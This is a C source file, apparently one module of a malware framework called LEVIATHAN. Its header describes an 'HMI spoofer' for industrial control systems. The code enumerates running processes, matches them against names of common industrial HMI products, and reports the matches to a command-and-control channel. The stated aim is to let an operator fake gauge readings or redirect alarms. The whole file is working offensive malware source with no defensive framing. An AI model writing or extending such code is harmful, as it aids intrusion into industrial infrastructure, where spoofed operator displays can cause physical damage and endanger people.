/*
 * LEVIATHAN — HMI SPOOFER (Tier 11, OT/ICS)
 * Detects running HMI (Human-Machine Interface) processes on the
 * host and tags them so the operator can pivot to a presentation-layer
 * spoof (fake gauge reading, redirected alarm, etc.) without touching
 * the underlying PLC.
 *
 * Identification uses the well-known HMI image names.
 */

#include "../include/roles.h"

void lv_role_hmi_spoofer(void) {
    static const wchar_t *hmis[] = {
        L"FactoryTalk", L"PanelView", L"InTouch", L"WinCC",
        L"Cimplicity",  L"iFix",      L"InduSoftWeb",
        L"Wonderware", L"CitectSCADA", L"SiemensWinCC",
        L"ProficyHMI",  L"GalaxyCommon",
        0
    };

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;

    PROCESSENTRY32W pe = { sizeof(pe) };
    u32 found = 0;
    u8 hits[16] = { 0 };
    if (Process32FirstW(snap, &pe)) {
        do {
            for (u32 i = 0; hmis[i] && i < sizeof(hits); i++) {
                if (wcsstr(pe.szExeFile, hmis[i])) {
                    hits[i] = 1;
                    found++;
                    break;
                }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);

    if (found == 0) return;

    u8 digest[32];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x484D4931;       /* "HMI1" */
    p += 4;
    *(u32 *)(digest + p) = found;
    p += 4;
    for (u32 i = 0; i < sizeof(hits) && p + 1 < sizeof(digest); i++) {
        if (hits[i]) digest[p++] = (u8)i;
    }
    lv_c2_send(digest, p);
}
